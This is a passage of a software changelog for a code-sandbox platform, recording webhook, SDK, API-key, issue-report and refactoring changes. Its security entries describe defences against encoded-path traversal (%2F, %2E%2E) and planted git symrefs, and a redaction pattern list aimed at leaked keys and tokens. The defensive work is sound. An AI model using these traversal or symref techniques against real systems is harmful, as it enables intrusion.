- Changed, B78 (CLI guard on `sandfort webhook rotate-secret`, a command that has not shipped in any release, so nothing to migrate and not BREAKING). The command no longer sends a rotation whose new secret would be thrown away: without `--json --show-secret` it exits 1 with `error: the rotation was not sent ...` before any HTTP call and names the command that shows the secret. The new flag `--discard-secret` rotates without printing the secret and prints a note that a second rotation inside the window ends the old secret at once. `--show-secret` together with `--discard-secret` is a usage error (exit 2). The security review found that running the old form twice inside the open window replaced the window and stopped the secret the receiver held from signing. Tests: `tests/test_sdk_webhook_rotate_b78.py`. `docs/governance.md` ("Replacing a webhook secret") says the same.

#### Round 116 (after tag v0.1.0-beta.96)
- B55.1a (issue report core, internal, no API change yet and no behaviour change on any deployment, nothing calls these modules). Four new modules hold the pure parts of the issue report that B55 adds later. `src/sandfort/domain/issue_report.py` (standard library only) has the six categories (`isolation_escape`, `network_policy`, `credential_exposure`, `resource_limit`, `audit_gap`, `other`), the text bounds (200 characters for the summary, 2000 for the detail), the audit action `sandbox.issue_reported` and the limits (10 reports per sandbox and 30 per key in a rolling hour, a 24 hour duplicate window over at most 200 rows). `src/sandfort/services/issue_text.py` has `normalise` (NFC, a `ValueError` that names the field for a control character other than newline and tab, a surrogate, a bidi control, a line separator, a Unicode tag character, a zero width space, a word joiner, an invisible operator or a byte order mark, or for a text over its bound after composition), `redact` (PEM and PGP private-key blocks, `sf_` keys, `sfs_`, `sfe_` and `sfe2_` tokens with their signature part, `Bearer` and `Basic` credentials, `SANDFORT_*=value` pairs and the userinfo of a URL are each replaced by `[redacted]`, the scan is linear, an unterminated quote after `SANDFORT_X=` takes the rest of the text, and the userinfo runs to the last `@` before the path), `clean_field` (`normalise` then `redact`, with the bound checked again after redaction because the marker can be longer than what it replaces) and `digest` (unsalted sha256 over the redacted, normalised category, summary and detail joined by a newline). `src/sandfort/services/issue_policy.py` has `find_duplicate` and `retry_after_s`, which work on audit rows the caller already fetched. `src/sandfort/services/emitted_events.py` has `EMITTED_EVENT_TYPES` (the five types emitted today plus `sandbox.issue_reported`) and `admits_any_emitted`, which applies the webhook dispatcher's filter rule to that list. `domain/events.py` and `services/events.py` are not edited. Tests first: `tests/test_issue_text_b55.py`, `tests/test_issue_policy_b55.py` and `tests/test_emitted_events_b55.py` (145 tests, all red before the modules existed). Sixteen hand-made mutants of the new logic were all caught. Review fixes in a second commit (found by review, not by any deployment): redaction no longer leaves the value of an unterminated or multi-line `SANDFORT_*` quote, the signature of an `sfs_`, `sfe_` or `sfe2_` token, the tail of a URL password that holds `@`, or the body of a PGP private-key block, and `normalise` refuses the invisible characters that can hide instructions from a person. The subdivision flag emoji (England, Scotland, Wales) is refused with the rest of the tag block. Fifteen further mutants of the fixes were all caught.
- Internal: B5 phase 2a, the wire of the egress report route (`docs/egress-v2-design.md` section 16.3). New `src/sandfort/egress/report_wire.py`, a pure module with no I/O that reads no settings and imports no `sandfort.config`. It derives two keys of its own from `SANDFORT_EGRESS_SECRET` (labels `sandfort/egress/report/request/v1` and `sandfort/egress/report/response/v1`), so a policy MAC never verifies as a report MAC and the reverse. The request header `X-Sandfort-Egress-Auth` signs `POST`, the path `/internal/egress/v1/reports`, the timestamp and the body hash. The response header `X-Sandfort-Egress-Signature` is bound to the request body hash. Both use the 30 s window of `policy_wire.MAC_WINDOW_S`. The body encoder and parser cover `nonce`, `instance`, `seq`, `final`, `span_s`, `age_s`, `dropped` and the per-sandbox entries. The parser raises `ReportWireError` for more than 1024 entries, a body over 256 KiB, a count outside 0 to 10^9, a class name outside `[a-z_]{1,32}`, an unknown or missing key, a duplicate JSON key the same sandbox id twice in one body, more than 64 classes in one entry, denied counts of one entry that add up to more than 10^9 and a body that is not UTF-8 (a BOM, UTF-16 and UTF-32 are refused). Nothing mounts the module or sends with it, so no client-visible behaviour changes and no route, setting or migration is added (`tests/test_egress_report_wire_b5.py`, `tests/test_egress_report_wire_limits_b5.py`).
- Internal (B47 step and B101a, two module splits, no behaviour change, nothing shipped to clients). The pure parse helpers of `src/sandfort/config.py` moved, byte for byte, into the new `src/sandfort/config_parse.py`: `parse_fault_injection`, `parse_cidrs`, `parse_ports`, `parse_dns_sink_address`, `brings_own_network_stack`, `parse_nameservers`, `parse_tier_list` and `is_reserved_env_name`, with only the constants they need (`ENV_PREFIX`, `MAX_PORT`, the list separators, the runtime family markers, the DNS sink port and variable name and the four `FAULT_*` names with `VALID_FAULTS`). `config_parse.py` imports nothing from `sandfort.config`. `config.py` imports all 22 moved names and lists them in `__all__`, so `from sandfort.config import parse_cidrs` or `from sandfort.config import DNS_SINK_ADDRESS_VAR` still gives the same object. Every `Settings` field keeps its name, default and environment variable, and the error texts are unchanged. `config.py` goes from 1083 to 975 lines, which frees room for the next setting. The line pin `CONFIG_LINE_LIMIT` in `tests/test_egress_tls_secret_settings_b13.py` stays at 1084.
- Internal (B101a). `SandboxResponse`, `public_env`, `IsolationResponse` and `sandbox_response` moved from `src/sandfort/api/schemas/sandboxes.py` into the new `src/sandfort/api/schemas/sandbox_views.py`, together with `VolumeMountView` and `ENV_VALUE_MASK`, which they use and which the request module does not. `sandboxes.py` re-exports all six as the same objects. The class names are unchanged, so the exported OpenAPI document is byte-identical (`tests/test_sandbox_views_split_b101.py` renders it and compares it with `openapi/sandfort.v1.json`). `sandboxes.py` goes from 500 to 317 lines and `sandbox_views.py` has 212.
- Tests first: `tests/test_config_parse_split_b47.py` (every moved name is the `config_parse` object, an AST check finds no `sandfort.config` import in `config_parse.py`, line ceilings, and the error texts and results of each parser pinned) and `tests/test_sandbox_views_split_b101.py` (same objects, class names, line ceilings, spec equality, env masking, and the node and snapshot withheld from a label-scoped caller).
- B101, webhook routes part (internal refactor, no behaviour change, nothing for a client to migrate). `src/sandfort/api/routes/webhooks.py` was 399 of 400 lines, so the delivery routes moved out. `list_deliveries`, `get_delivery` and `redeliver`, with `DeliveryScan`, `_matches`, `_matching` and the scan limits `SCAN_BATCH` and `SCAN_CAP`, are now in `src/sandfort/api/routes/webhook_deliveries.py`. The dependencies both modules use (the org-wide writer dependency that answers 403 to a key with sandbox labels, the `Writer`, `Uow` and `Recorder` annotations, the endpoint lookup and the endpoint audit row) are in `src/sandfort/api/routes/webhook_common.py`. `webhooks.py` includes the delivery router after its endpoint routes, so the paths, the route order, the operation ids and the scopes are unchanged and `create_app().openapi()` still equals `openapi/sandfort.v1.json` (92 operations in 71 paths). `app.py` is not edited. `webhooks.py` is now 187 lines, which leaves room for the secret rotation route (B78). `tests/test_webhook_routes_split_b101.py` pins the route sequence, the dependency of every route on the org-wide writer, the spec equality and the file sizes. `tests/test_webhook_api_detail_r60.py` now patches `_CLOCK`, `SCAN_BATCH` and `SCAN_CAP` on the module that owns them.
- Internal, B123 (src half, refactor, no behaviour change, nothing shipped). `src/sandfort/services/volumes.py` (697 lines) is split so every file stays under 400 lines. The sandbox mount code moved unchanged to the new `src/sandfort/services/volume_mounts.py` (the mount constants and reserved labels, `MountRequest`, `VolumeMount`, `provider_volume_name`, `is_reserved_label`, `user_labels`, `encode_mounts`, `decode_mounts`, `encode_mount_requests`, `take_mount_requests`, `validate_mount_requests`, `mount_scopes`, `refuse_label_scoped_mounts`, `resolve_mounts` and the private `_mode_entry` and `_mount_path_problem`). The in-use and listing helpers moved unchanged to the new `src/sandfort/services/volume_conflicts.py` (`MOUNT_SCAN_PAGE`, `mounting_sandboxes`, `in_use_conflict` and the private `_list_matching`, `_list_filters` and `_is_live`). `unrecovered_restore_conflict` and `RESTORE_UNRECOVERED` went to `volume_mounts.py` rather than `volume_conflicts.py`, because `resolve_mounts` raises that conflict and `mounting_sandboxes` needs `decode_mounts`, so the other placement would make the two modules import each other. `volume_conflicts.py` imports `volume_mounts.py`, never the reverse, and neither imports `volumes.py`. `volumes.py` keeps `VolumeService`, `TARGET_TYPE`, `RESTORE_ACTION`, `ORG_ID_LABEL` and `VOLUME_ID_LABEL` and re-exports every moved name through `__all__`, so the 32 source and test files that import `sandfort.services.volumes` needed no edit. The moved module notes in the old docstring (mount access and the size limit) went with the code. The moved code keeps `sandfort.services.volumes` as its logger name, because it is the `logger` field of every JSON log line, so the "unreadable volume mount record" error is logged exactly as before (pinned in `tests/test_volumes_split_b123.py`). Every one of the 36 top-level definitions of the old file is byte for byte the same in its new place (checked with an AST segment comparison). Tests first: `tests/test_volumes_split_b123.py` (every moved name is importable from `volumes` and is the same object as in its new module, neither new module imports `volumes`, `volume_mounts.py` does not import `volume_conflicts.py`, all three files are under 400 lines), plus pins on the moved logic that the older tests left open (exactly 16 mounts pass and 17 are refused, a sandbox is live only when it is neither destroyed nor deleted, `mounting_sandboxes` reads past a full page of 200 and skips dead sandboxes).
- B123b (test refactor, no behaviour change, nothing shipped). `tests/test_egress_policy_v2_read_b13.py` (552 lines) is split by topic so every file stays under 400 lines. The shared constants, `Route`, `Steps`, the `route` fixture and the helpers (`_signed`, `_body`, `_v2`, `_admit` and the rest) moved unchanged to `tests/egress_policy_v2_support.py` (not a test module). `test_egress_policy_v2_read_b13.py` (204 lines) keeps the policy route reads, the parsing of `tls` in a signed answer and the cache entry. `tests/test_egress_policy_v2_read_proxy_b13.py` (256 lines) takes admission, the tunnel registry, the review-fix tests and the egress module size pins, so the `proxy.py <= 380` pin moved intact. `tests/test_egress_policy_v2_read_e2e_b13.py` (42 lines) takes the one test that reads the real v2 route through `make_app`. The 58 collected test ids are the same before and after (the review of this lane added one pin, so the docstring of the support module names the file that holds the cache entry), and every moved definition is identical to the original (compared as syntax trees), so no assertion was weakened.
- Security, B137 (Low, not breaking). The worker-role application (`create_worker_app` in `src/sandfort/api/app.py`, the app that serves health probes only) kept FastAPI's defaults, so an unauthenticated `GET /openapi.json`, `/docs` and `/redoc` answered 200 on it, and it did not run the security-headers middleware. It now passes `openapi_url=None`, `docs_url=None` and `redoc_url=None` (all three answer 404, and the docs pages stay off even if a spec url is set later) and adds `SecurityHeadersMiddleware`, so its `/healthz` carries the same fixed headers and `X-Robots-Tag: noindex` as the api role's. The function stays in `app.py` because moving it would import `_worker_lifespan` back from `app.py`, a cycle. Tests: `tests/test_worker_app_b137.py`.
- Security, B66 (Low, not breaking). A `/v1/` request whose raw path holds an encoded slash or backslash (`%2F` or `%5C`, in any letter case) is refused with 400 `VALIDATION_ERROR` ("encoded slash or backslash in the path is not allowed") before routing and authentication, so no audit row is written. The new ASGI middleware `EncodedPathGuardMiddleware` (`src/sandfort/api/encoded_path_guard.py`, one `add_middleware` line in `create_app`) sits inside the request id, telemetry and security-headers middlewares, so the 400 carries the request id and the fixed headers. The same refusal covers two decoded forms of the same disagreement: a literal backslash in the decoded path and a decoded `.` or `..` segment (`%2E%2E`), the latter with its own message ("dot segment in the path is not allowed"), because a proxy may read a backslash as a separator or resolve a dot segment while this app routes either as an ordinary parameter. A websocket handshake is refused the same way. No route has a path-typed parameter, so such a request used to fail to match a route and answer 404: the visible change is 404 to 400. The query string is not part of the path, so a fs `path` value with `%2F` is unaffected, and so is every prefix other than `/v1/` (`/console`, `/scim`, `/metrics`, `/robots.txt`, the preview proxy). The exported spec is unchanged. Tests: `tests/test_encoded_path_b66.py`.
- Tests: the sanitiser timing checks are now ratio based, which removes the load flake seen in the round 115 integration (B138 follow-up, tests only, no behaviour change, nothing shipped). The nine timing test functions (16 collected cases) in `tests/test_cli_sanitise_r56b.py`, `r56c.py`, `r57b.py`, `r57c.py`, `r58.py` and `r59.py` no longer compare wall-clock time with a fixed limit (`0.3 s`, `TIME_BUDGET_S`, `TIME_LIMIT_SECONDS`, `CREDENTIAL_LIMIT_SECONDS`, and in `r57c.py` a ratio of one run to a doubled one plus a slack). Each now calls `assert_linear_time` from `tests/linear_time_support.py`, the helper that the `*_stay_linear` tests of `tests/test_cli_sanitise_r60.py` already use. It times the stage on an input and on one 8 times larger, in CPU time of the thread, and fails when the larger one takes more than 24 times as long. Every functional assertion is unchanged, the unused limit constants and `time.perf_counter` calls are gone, and the number of collected tests is the same (445 for the six files, the same ids). Checked with temporary quadratic mutants (a nested loop over the input added to `mask_fragments`, `mask_queries`, `mask_raw_userinfo`, `mask_credentials`, `sanitise_text` and the bare across-breaks pattern, loaded through a scratch pytest plugin and not committed): every converted timing test fails on its mutant and passes on the real code. For `mask_credentials` and `mask_raw_userinfo` the mutant sits after the cut to `MAX_RAW_CHARS`, which is where the original fixed limits caught a slow pattern. Because both stages cut their input to `MAX_RAW_CHARS` (2000) before any pattern runs, their timing tests (`tests/test_cli_sanitise_r58.py`, `tests/test_cli_sanitise_r56c.py`) use `MAX_RAW_CHARS` as the large size, so the two inputs (250 and 2000 characters) reach the patterns uncut and the full factor of 8 applies. A larger size would be cut to one size and the ratio would stay near 1 whatever the masking costs. The check keeps the limits that `tests/linear_time_support.py` documents, so a quadratic cost that is a small share of a stage's linear work, or one that adds under about 120 ms on 2000 characters, is not seen.
- B126 (fixed). The MCP tools `download_text_file` and `download_binary_file` now pass `max_bytes=1048576` to `sandbox.fs.read_bytes`, so a download that grows past 1 MiB is stopped while it is read and never held in memory whole. The tool answers `error: <path> is over the 1 MiB limit; not returned`, without a byte count. The earlier check on the length after the read stays as a backstop, with its old text. Any other `InvalidResponseError` keeps its own text. `mcp_server/pyproject.toml` now requires `sandfort-sdk>=0.1.0b95`, the first SDK with `read_bytes(max_bytes=...)`. The package version stays 0.1.2. `mcp_server/README.md` names the behaviour. Tests: `tests/test_mcp_server_fs.py` (the cap is passed by both tools, the message, an endless stream is read at most one chunk past the limit, exactly 1 MiB still downloads, the SDK floor), and the stub `read_bytes` in `tests/test_mcp_server.py` accepts `max_bytes`.
- B76 (CLI half, BREAKING). `sandfort snapshot export` and `sandfort volume export` take `--force` and check the `-o` target with `plan_target` (the same check `audit export` uses) before any request is sent. An existing regular file is refused with `<path> already exists; use --force to overwrite` and exit 1, the file is left unchanged and no request goes out. A directory is refused too. A target that is not a regular file (the null device, a FIFO, a terminal) is written directly and is not refused. A new path needs no `--force`. The same holds for a file that another process creates at `-o` while the download runs: the export is written to a temporary file beside the target (new `cli/src/sandfort_cli/export_file.py`), and without `--force` the target is checked again just before the rename (`atomic_write.publish`, as `audit export` does), so the newer file is kept, the temporary file is removed and the command exits 1 with `<path> was created during the export and was not overwritten; use --force to overwrite`. The SDK methods `client.snapshots.export` and `client.volumes.export` are unchanged and still replace their target. A symlink at `-o` is now followed, as in `audit export`, so with `--force` the file it points to is replaced and the link is kept. `docs/connect-guide.md` says so in the snapshot and volume export sections. Tests: `tests/test_cli_export_force_b76.py`.
- Migration (B76). (BREAKING) A script that overwrites an existing export file with `sandfort snapshot export -o FILE` or `sandfort volume export -o FILE` now fails with exit 1. Add `--force` to those commands where the overwrite is intended.
- B79 (webhook receivers, additive). Both SDKs now verify a delivery the way the server signs it. Python: `sandfort_sdk.verify_signature(secret, headers, body, *, tolerance_s=300, now=None)` in the new `sdk/python/src/sandfort_sdk/webhook_verify.py` returns `None` or raises `WebhookVerificationError` (a `SandfortSDKError`), both exported from `sandfort_sdk`. TypeScript: `verifyWebhook(secret, headers, body, { toleranceS, now })` in the new `sdk/typescript/src/webhook-verify.ts` on `node:crypto` (`createHmac`, `timingSafeEqual`) throws `WebhookVerificationError` (a `SandfortError`), and a negative tolerance throws `ValidationError`. Both read the Standard Webhooks headers `webhook-id`, `webhook-timestamp` and `webhook-signature` case-insensitively (TypeScript takes a `Headers` object or a plain record), compute HMAC-SHA256 over `<id>.<timestamp>.<body>` with the base64 part of the `whsec_` secret, accept any one of several space separated `v1` entries, compare every entry in constant time, refuse a timestamp more than the tolerance from now (exactly at the tolerance passes, one second more is refused) and refuse a timestamp that is not plain ASCII digits. The error texts never contain the secret or a signature. They check one secret per call, so a receiver that is replacing a secret calls once per secret.
- Tests first for B79: `tests/fixtures/webhook_vectors_b79.json` holds three vectors signed by `sandfort.webhooks.signing.sign_headers` with a fixed secret. `tests/test_sdk_webhook_verify_b79.py` asserts the fixture equals a fresh server signature, then the passes (every vector, a rotated second entry, exactly at the tolerance, text body, upper case header names) and the refusals (a one byte body change, a wrong secret, a missing header, 301 s old and 301 s ahead, malformed timestamps, an empty or non-ASCII signature, an unusable secret, no secret or signature in any error). `sdk/typescript/tests/webhook-verify.test.ts` runs the same vectors and refusals against the TypeScript SDK, and `sdk/typescript/tests/scaffold.test.ts` pins the two new runtime exports.
- B88 (create answer versus every other answer, not breaking against this server). The server sends `secret` on the answer of create only (`EndpointWithSecretResponse`), and the SDKs now enforce that. Python: `WebhookEndpoint.from_created_payload` requires `secret` and `WebhookEndpoint.from_payload` raises `InvalidResponseError` when a payload carries a non-null `secret`, and `webhooks.create` (sync and async) uses the first while get, list, update and delete use the second. TypeScript: `createdEndpointFromPayload` for create, and `endpointFromPayload` refuses a non-null `secret` with `InvalidResponseError` (a `secret: null` is accepted, as in Python). A create answer without a secret is also an `InvalidResponseError`. The messages never contain the secret. No answer of this server changes, so no client of this server is affected. A client that points the SDK at a server that sends a secret outside create now gets the error. `tests/test_sdk_webhook_secret_b88.py` and `sdk/typescript/tests/webhooks.test.ts` cover get, list, update, delete and create in both directions, and `tests/test_sdk_webhooks_r60.py` and the TypeScript create test now feed create answers that carry a secret.
- B64 (docs). `sdk/typescript/README.md` no longer says the preview `url` and `browserUrl` stay enumerable and are unmasked. It says `console.log`, `util.inspect` and `JSON.stringify` print them with the token masked (`sdk/typescript/src/sandbox-ops.ts`, `withMaskedUrls`), and that a spread or `Object.assign` copy carries the real values. The Python `PreviewInfo` docstring says that only `repr` masks the token and that `dataclasses.asdict` carries the real values.
- G18-1, SDK part (package metadata, no version bump). `sdk/python/pyproject.toml` gains `readme = "README.md"`, `keywords`, `classifiers` and `[project.urls]` (Homepage `https://sandfort.dev`, Documentation `https://docs.sandfort.dev`, Repository, Changelog and Issues on `https://github.com/malinele/sandfort`). `sdk/typescript/package.json` gains `repository` (type git, directory `sdk/typescript`) and `bugs`. The Install section of `sdk/python/README.md` now says `pip install --pre sandfort-sdk` and no longer says the package is not on a package index. `tests/test_package_metadata_g18.py` pins all of this.
- Review fixes for B79 (additive, tighter refusals). Both verifiers now refuse an empty secret (`""` or `whsec_`) with `WebhookVerificationError("the webhook secret is empty")`, because an empty HMAC key lets anyone sign a delivery. Python raises `ValueError` for a non-finite `now` or `tolerance_s` and TypeScript throws `ValidationError` for a non-finite `now`, since NaN used to switch the freshness check off. Python `verify_signature` refuses a delivery that carries `webhook-id`, `webhook-timestamp` or `webhook-signature` more than once (a multi-value header mapping read the first `webhook-id` while the verifier read the last, which let a replay slip past a dedupe on `webhook-id`). It refuses a timestamp longer than 12 digits and a `webhook-id` that is not encodable as text with `WebhookVerificationError` instead of `OverflowError` or `UnicodeEncodeError`. The `docs/governance.md` recipe now reads `webhook-id` case-insensitively. A receiver that passed an empty secret or a duplicated header before now gets an error, which is the intent. `tests/test_sdk_webhook_verify_b79.py` and `sdk/typescript/tests/webhook-verify.test.ts` cover each case, and `tests/test_sdk_webhooks_r60.py` (outside the lane's file list) was edited so its create answers carry a secret.
- Docs (B79). `docs/governance.md` gets a "Receiving deliveries" section (verify first against the raw body, then deduplicate on `webhook-id`, then process and answer 2xx) with a Python recipe, and both SDK READMEs get a short receiver section.
- Docs, client notice drafts (B6, B72, B59, B24, B26). Three drafts in `marketing/pilot/`, all marked "Status: draft, not sent". Nothing was sent or published. `notice-2026-12-beta-terms-amendment.md` is one message for every hosted beta organisation. It restates `docs/beta-terms.md` section 9 as amended on 2026-11-29 (the `operator` key, the platform-admin rows, the `operator-audit-follow` monitor key) and section 10 (the operator-side copy, the encrypted disk and the record of processing), and asks for a retest of audit export with `to=`, `from=` and both. The retest names the signed `filtered: true` and `unfiltered: true` head markers, `--require-complete`, and the continuation pin and freshness bound from B84. `note-2026-12-gvisor-process-cap.md` (B24) explains the `nproc` cap of 512 per uid on `gvisor`, why `pids.max` reads `max`, the stop near 509 with `EAGAIN`, and the `CAP_SETUID` caveat, with a link to `docs/isolation-tiers.md`. `notice-draft-default-block-network.md` (B26) is marked DRAFT and not decided. It describes what `SANDFORT_DEFAULT_BLOCK_NETWORK=true` would change on the beta, what would break, and the per-sandbox `egress_allowlist` alternative. Every claim in the drafts has its source in the drafting notes of each file. The amendment notice also explains the `platform_admin` / `sandfort-admin` actor rows and the two `request.denied` setup events, keeps the per-process caveat on the hourly `audit.read` limit word for word from the terms, and flags the record of processing sentence for owner approval next to the FileVault one. `tests/test_notice_beta_terms_amendment_w1l12.py` pins these points.
- Decision notes (internal, no code change, nothing shipped, lane W1-L14). `.context/decisions.md` gets the B3 security review of the read-only `/console` page (`src/sandfort/api/routes/console.py`, `console_assets.py`, `console_audit.py`). The content security policy and the dom handling pass, and no finding is Critical or High. Nine Low and Info findings are listed with file and line: no limit on the unauthenticated page, polling that goes on after a 401 or 403, a refresh that can show the previous key's data after a key switch, three panels that fail together for a narrow key, no disconnect control, and four Info items. Only the 401 case of that polling (a revoked, expired or wrong key) counts toward the optional per-address auth failure limit, and a 403 does not. The verdict keeps `/console` closed on the hosted beta until the polling, stale-refresh and coupled-panel findings are fixed with tests first, the CSP, frame header and robots header assertions that the tests miss are pinned by a test, and the page has a request limit at the edge or in the app. The same entry holds the B41 note on the edge controller (the upstream ingress-nginx repository is archived, NGINX Gateway Fabric is the proposed target, host by host cutover with api first and preview last, and a carry-over list of the edge settings), B70 (no separate `webhooks:read` scope for now, because the scope catalog is frozen and the 403 for label-scoped keys already closes the hole), B14 98d (deferred until a runsc measurement on the beta VM), B101c (a ratchet test instead of a rule change), B1 (an operator list of org ids, command text only, the exit code later) and a correction of the round 114 B76 line, which now says the CLI refuses an existing export file with exit 1 through `CliError`. The new `.context/psl-request-b30.md` holds the Public Suffix List material for `preview.sandfort.dev` (list patch, `_psl` TXT record, owner steps) and recommends holding the request, because the list's guidelines and pull request template decline projects with fewer than a few thousand users.
- B81 (additive). `GET /v1/api-keys?status=` now accepts `expired` next to `active` and `revoked`. It returns the keys whose computed `status` is `expired`: past their `expires_at` and not revoked, because revoked wins over expired, so a key that is both revoked and expired is listed by `status=revoked` only. The filter in `src/sandfort/api/routes/api_keys.py` already compared the computed status of each row, so no repository change was needed. An unknown value still answers 422 `VALIDATION_ERROR`. The clients follow: the Python SDK (`ApiKeyListStatus` and the check that raises `ValueError` before a request, sync and async), the TypeScript SDK (`API_KEY_LIST_STATUSES`) and `sandfort key list --status expired`. Migration: none, no existing request changes its answer.
- B104 (additive). `ApiKeyResponse` (the list rows and the create and revoke answers) gains `platform_admin`, a boolean set from the stored key. It is true for a key the host operator minted with `sandfort-admin bootstrap`, or with `create-org` or `create-key` and `--platform-admin`, and false for every key created through the API. Python `ApiKeyInfo.platform_admin` and TypeScript `ApiKeyInfo.platformAdmin` default to false when the field is absent, so an older server still loads. `sandfort key list` prints one `<id>  platform admin: yes` line per platform-admin key after the table and nothing for an ordinary key, and `--json` carries the field on every row. There is no `key get` command and no `GET /v1/api-keys/{id}` route, so the list is the only single-key view. Migration: none.
- The exported spec `openapi/sandfort.v1.json` and its copies `site/docs/openapi.json` and `site/docs/openapi.json.sha256` were regenerated. The count stays 92 HTTP operations on 71 paths.
- Tests first: `tests/test_api_keys_status_filter_b81.py` (active, expired, revoked-and-expired and revoked keys, each filter, no filter, and the 422), `tests/test_api_key_platform_admin_b104.py` (a key minted with `--platform-admin` shows true and an ordinary key false, both agreeing with `GET /v1/auth/whoami` on the key id), `tests/test_cli_keys_b81_b104.py` (the CLI and the Python SDK) and `sdk/typescript/tests/api-keys.test.ts` plus `openapi-conformance.test.ts` (the query value and the parsed field, and the spec enum against `API_KEY_LIST_STATUSES`). `tests/test_cli_r43.py` no longer expects `expired` to be rejected by the SDK status check.
- Added, B55 server (B55.1b, B55.2, B55.3, additive). A sandbox can report a problem it found in its own isolation. `POST /v1/sandboxes/{sandbox_id}/issues` (scope `sandboxes:write`) takes `category` (`isolation_escape`, `network_policy`, `credential_exposure`, `resource_limit`, `audit_gap` or `other`), `summary` (1 to 200 characters) and `detail` (up to 2000 characters, default empty). It writes one audit row with action `sandbox.issue_reported` on the sandbox and answers 201 with `id` (the id of that audit row), `sandbox_id`, `category`, `summary`, `detail`, `redacted`, `sha256` and `created_at`. `GET /v1/sandboxes/{sandbox_id}/issues` (scope `sandboxes:read`, no query parameters) answers the newest 200 reports of the sandbox, newest first. The text comes from code in the sandbox, so it is untrusted, and it is redacted on a best-effort basis before it is stored (`services/issue_text.py`: keys and tokens, bearer and basic credentials, `SANDFORT_*` pairs, URL userinfo and private key blocks become `[redacted]`, and `redacted` is then true). A control character other than newline and tab, an invisible or bidi character, an unknown category, an unknown field and a text over its bound before or after redaction answer 422 `VALIDATION_ERROR`. A missing sandbox, another org's sandbox, a sandbox outside the key's label scope and a destroyed sandbox answer 404 on `POST`. A stopped sandbox may report, and the reports of a destroyed sandbox stay listed. A report identical to one filed for the same sandbox in the last 24 hours (same `sha256`) answers 200 with that earlier report, writes nothing and counts against no limit. A sandbox may file 10 reports and a key 30 in a rolling hour, counted from the audit rows. The next one answers 429 `RATE_LIMITED` with `details.retry_after_s` (1 to 3600) and a `Retry-After` header. The audit row and the outbox event are written in one unit of work after `uow.audit.latest_link`, which on Postgres locks the org row for the audit chain, so the count and the write run one at a time per org. No driver call is made. Each new report publishes the event `sandbox.issue_reported` with the payload `sandbox_id`, `report_id`, `category`, `redacted` and `state` (the sandbox state) and never the summary or the detail. The event reaches webhook endpoints whose filter is empty, `*` or `sandbox.*`, and an endpoint that names other types does not get it. A report records a problem and does not fix it. New files: `src/sandfort/services/issue_reports.py`, `src/sandfort/api/schemas/issue_reports.py` and `src/sandfort/api/routes/sandbox_issues.py`, with two lines in `src/sandfort/api/app.py`. The exported spec `openapi/sandfort.v1.json`, `site/docs/openapi.json` and `site/docs/openapi.json.sha256` were regenerated and count 94 HTTP operations on 72 paths (92 on 71 before). `README.md`, `site/index.html` and `site/run-ai-code-on-your-own-hosts.html` state the new count. Tests first: `tests/test_issue_reports_api_b55.py`, `tests/test_issue_reports_limits_b55.py` (frozen clock) and `tests/test_issue_reports_event_b55.py`, plus the route entry in `tests/audit_coverage_table_r96.py` and the count pin in `tests/test_whoami_r109.py`.
- Migration (B55): none for any existing request. A webhook receiver whose filter is empty, `*` or `sandbox.*` now also gets `sandbox.issue_reported` and should handle or ignore that type.
- B55 review fixes (W2-M1). `GET /v1/sandboxes/{sandbox_id}/issues` reads audit rows, so a successful listing now leaves an `audit.read` row with `route` `issues`, the calling key as actor and the org as target, at most one per key and route in an hour, with the calls in between counted into the next row as `reads_coalesced` (the same `AuditReadRows` writer that `GET /v1/audit-events` uses). A listing refused with 404 leaves no row. The route stays readable with `sandboxes:read` and by a label-scoped key, and the description now names `GET /v1/audit-events` (it said `GET /v1/audit`). New tests pin the duplicate digest: a report that differs from an earlier one only in `detail` or only in `category` answers 201 with a new id, and the 201 answer carries `sha256` equal to `issue_text.digest(category, summary, detail)`. A call-order test pins that the service calls `uow.audit.latest_link` before it counts the reports, so the org lock on Postgres is taken before the hourly count. The spec and its site copies were regenerated for the new description and the count stays 94 HTTP operations on 72 paths.
- Security, B132 (Low, round 114 review of B130, no API change). A credentialed push or pull now sweeps the other remotes before the remote call. After the config check, and before the fetch or push, the server deletes with `git update-ref --no-deref -d`, so never through a symref, `refs/remotes/<y>/<branch>` of every other configured remote `y` whose `url` or `pushurl` may name the same repository as `remote_url`, and every symbolic ref under `refs/remotes/` that `git for-each-ref` lists. The match is the new `same_target` in `src/sandfort/toolbox/git_credentials.py`, looser than the bound-url check on purpose (host and scheme case, a default port, userinfo, a query, a fragment, path case, percent escapes, trailing slashes and a `.git` suffix are ignored), because deleting one tracking ref too many only costs a refetch. The matching, the listing and the deletes are in `src/sandfort/toolbox/git_refs.py` (`sibling_remotes`, `listed_symrefs`, `sweep_remote_refs`), and `src/sandfort/toolbox/git.py` calls the sweep in two lines. Before, the server deleted only the tracking ref of the remote the caller named, so a second remote with the pushed url and a symref planted at its own `refs/remotes/<y>/<branch>` could still make a git 2.56 push move another local branch. Limits: an uncredentialed push or pull with `remote_url` lists no config and runs no sweep, and a process still running in the sandbox can plant a symref again between the sweep and the call (the live-process class, B13). `docs/security.md` says so in place of the sentence that named B132 as open.
- (BREAKING, B132, narrow) A credentialed push or pull now deletes every symbolic ref under `refs/remotes/`, including a remote's `HEAD` such as `refs/remotes/origin/HEAD` that a clone made. It answers 422 with field `remote_url`, before anything is deleted or sent, when more than 16 other configured remotes match `remote_url`, when `refs/remotes/` holds more than 64 symbolic refs, when the ref listing was cut by the output cap, or when a matching remote name or the ref listing is not valid UTF-8. A failed listing answers 409 (`git for-each-ref failed`).
- Migration (B132). (BREAKING) A script that reads `origin/HEAD` after a credentialed push or pull puts it back with `git remote set-head origin <branch>`, which needs no network. A repository with more than 16 remotes pointing at the pushed url, or more than 64 symbolic refs under `refs/remotes/`, removes the extra remotes or refs, or pushes without a credential.
- Tests first for B132: `tests/test_toolbox_git_sibling_refs_b132.py` (the `same_target` table, `sibling_remotes` with case-kept names, the excluded named remote, skipped names and the 16-remote cap, then FakeDriver argv: the listing and the deletes after the config check and before the fetch or push, the dedupe against the named tracking ref, the symref cap of 64, a cut listing, lines outside `refs/remotes/`, a failed listing, a url as remote, and no sweep without a credential) and `tests/test_toolbox_git_sibling_refs_real_b132.py` (real git on this host through `tests/git_redteam_support.py`: remote `y` with the bound url and `refs/remotes/y/main` planted as a symref to `refs/heads/other`, after a credentialed push and a credentialed pull the symref is gone and `other` did not move). The host git is 2.39, so the real tests prove the deletion, not the git 2.56 follow. `tests/test_toolbox_git_refs_r112.py`, `tests/test_toolbox_git_fetch_refspec_b130.py` and `tests/test_toolbox_git_pull_split_b97b.py` now expect the `for-each-ref` listing in their pinned argv sequences.
